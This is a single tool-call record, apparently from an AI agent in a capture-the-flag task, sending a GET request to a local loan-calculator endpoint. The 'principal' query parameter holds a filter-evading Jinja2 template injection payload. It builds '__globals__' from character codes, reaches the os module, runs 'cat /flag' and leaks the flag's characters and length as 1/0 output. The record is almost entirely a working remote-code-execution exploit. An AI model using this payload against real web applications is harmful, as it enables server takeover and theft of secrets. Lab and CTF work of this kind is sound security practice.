# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw6XWA.-pXM_J7ojnEk0vZ0YmxM4Ok5UlI"},"max-body-size":2048,"method":"GET","query":{"payment":"100","principal":"{{params(p)}}","term":"60"},"timeout":25,"url":"http://127.0.0.1:32971/total_loan_payments","variables":{"p":["{% set UG=\"%c%cglobals%c%c\"%(95,95,95,95) %}{% set O=lipsum|attr(UG)|attr(\"get\")(\"os\") %}{% set S=O|attr(\"popen\")(\"cat /flag\")|attr(\"read\")() %}{% set G2=\"%c%cgetitem%c%c\"%(95,95,95,95) %}{% if S|attr(G2)(23)==\"-\" %}1{% else %}0{% endif %}{% if S|attr(G2)(28)==\"-\" %}1{% else %}0{% endif %}{% for i in range(42,47) %}{% if S|length==i %}1{% else %}0{% endif %}{% endfor %}"]}},"identifier":"final_verify_flag"}
```

